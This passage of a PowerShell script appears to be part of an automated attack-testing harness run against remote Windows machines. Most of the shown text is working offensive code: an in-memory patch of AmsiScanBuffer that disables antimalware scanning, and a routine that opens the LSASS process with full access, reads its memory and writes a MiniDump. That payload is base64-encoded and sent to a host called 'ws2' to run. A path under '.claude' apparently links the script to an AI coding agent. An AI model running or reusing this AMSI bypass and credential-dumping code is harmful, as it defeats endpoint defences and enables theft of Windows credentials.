[DllImport("kernel32.dll")] public static extern bool VirtualProtect(IntPtr a, UIntPtr s, uint n, out uint o);
"@ -Name "K32L" -Namespace "Win32L" -PassThru | Out-Null

    $h = [Win32L.K32L]::GetModuleHandle("amsi.dll")
    $a = [Win32L.K32L]::GetProcAddress($h, "AmsiScanBuffer")
    $old = 0
    [Win32L.K32L]::VirtualProtect($a, [UIntPtr]6, 0x40, [ref]$old) | Out-Null
    $patch = [byte[]](0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3)
    [System.Runtime.InteropServices.Marshal]::Copy($patch, 0, $a, 6)
    $out += "  AMSI=BYPASSED`n"
} catch {
    $out += "  AMSI=FAIL $_`n"
}

# Now Add-Type for LSASS read
try {
    Add-Type -MemberDefinition @"
[DllImport("kernel32.dll", SetLastError=true)] public static extern IntPtr OpenProcess(uint a, bool i, int p);
[DllImport("kernel32.dll", SetLastError=true)] public static extern bool ReadProcessMemory(IntPtr h, IntPtr b, byte[] buf, uint s, out int r);
[DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr h);
[DllImport("dbghelp.dll", SetLastError=true)] public static extern bool MiniDumpWriteDump(IntPtr hProcess, int ProcessId, IntPtr hFile, int DumpType, IntPtr ExceptionParam, IntPtr UserStreamParam, IntPtr CallbackParam);
"@ -Name "LSASS_API" -Namespace "Win32_LSASS" -PassThru | Out-Null
    $out += "  ADD_TYPE=OK`n"
} catch {
    $out += "  ADD_TYPE=FAIL $_`n"
}

# Get LSASS info
$lsass = Get-Process lsass -ErrorAction SilentlyContinue
$out += "  LSASS_PID=$($lsass.Id) WS=$([math]::Round($lsass.WorkingSet64/1MB))MB MODULES=$($lsass.Modules.Count)`n"

# Open LSASS with PROCESS_ALL_ACCESS
$hLsass = [Win32_LSASS.LSASS_API]::OpenProcess(0x1FFFFF, $false, $lsass.Id)
$err = [System.Runtime.InteropServices.Marshal]::GetLastWin32Error()
$out += "  LSASS_OPEN=$($hLsass -ne [IntPtr]::Zero) HANDLE=$hLsass ERR=$err`n"

if ($hLsass -ne [IntPtr]::Zero) {
    # Read first 4096 bytes of LSASS memory (PE header area)
    # Get base address from modules
    $baseAddr = $lsass.MainModule.BaseAddress
    $out += "  LSASS_BASE=$baseAddr`n"

    $readBuf = [byte[]]::new(4096)
    $read = 0
    $rOk = [Win32_LSASS.LSASS_API]::ReadProcessMemory($hLsass, $baseAddr, $readBuf, 4096, [ref]$read)
    $rErr = [System.Runtime.InteropServices.Marshal]::GetLastWin32Error()
    $out += "  LSASS_READ_OK=$rOk BYTES=$read ERR=$rErr`n"

    if ($rOk -and $read -gt 0) {
        # Check PE header
        $dosHdr = [System.Text.Encoding]::ASCII.GetString($readBuf, 0, 2)
        $out += "  LSASS_PE_HEADER=$dosHdr`n"
        $hexDump = ($readBuf[0..31] | ForEach-Object { '{0:X2}' -f $_ }) -join ' '
        $out += "  LSASS_FIRST_32=$hexDump`n"
    }

    # Full MiniDump to file
    $dumpPath = "$env:TEMP\ws2_lsass_iter13b.dmp"
    $fileHandle = [System.IO.File]::Create($dumpPath)
    $sfh = $fileHandle.SafeFileHandle
    $dumpOk = [Win32_LSASS.LSASS_API]::MiniDumpWriteDump($hLsass, $lsass.Id, $sfh.DangerousGetHandle(), 2, [IntPtr]::Zero, [IntPtr]::Zero, [IntPtr]::Zero)
    $dumpErr = [System.Runtime.InteropServices.Marshal]::GetLastWin32Error()
    $fileHandle.Close()

    if ($dumpOk -and (Test-Path $dumpPath)) {
        $dumpSize = (Get-Item $dumpPath).Length
        $dumpHdr = [System.IO.File]::ReadAllBytes($dumpPath) | Select-Object -First 4
        $dumpMagic = [System.Text.Encoding]::ASCII.GetString($dumpHdr)
        $out += "  MINIDUMP=OK SIZE=$([math]::Round($dumpSize/1MB,1))MB MAGIC=$dumpMagic`n"
        Remove-Item $dumpPath -Force -ErrorAction SilentlyContinue
    } else {
        $out += "  MINIDUMP=FAIL ERR=$dumpErr`n"
    }

    [Win32_LSASS.LSASS_API]::CloseHandle($hLsass) | Out-Null
}

Write-Output $out
'@

$b64lsass = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($lsassPayload))
Run-Test -testName "LSASS_READ_WS2" -machineId $ws2 -scriptName "st3_b64exec.ps1" -args_val $b64lsass -timeoutSec 180

# ============================================================
# SUMMARY
# ============================================================
$elapsed = (Get-Date) - $startTime
Write-Output "`n========================================="
Write-Output "=== ITER13B FIXUP COMPLETE ==="
Write-Output "========================================="
Write-Output "Elapsed: $([math]::Round($elapsed.TotalMinutes, 1)) minutes"
Write-Output "Tests: $($results.Count)"
$passCount = ($results.Values | Where-Object { $_.Status -eq 'Succeeded' }).Count
$failCount = $results.Count - $passCount
Write-Output "Pass: $passCount / $($results.Count) | Fail: $failCount"
Write-Output ""
foreach ($r in $results.GetEnumerator() | Sort-Object Name) {
    Write-Output "  $($r.Key) : $($r.Value.Status) at $($r.Value.Timestamp)"
}

# Save results
$jsonResults = $results | ConvertTo-Json -Depth 3
$jsonResults | Set-Content 'C:\Users\akefa\.claude\plans\iter13b_results.txt' -Encoding Unicode -Force
Write-Output "Results saved to iter13b_results.txt"
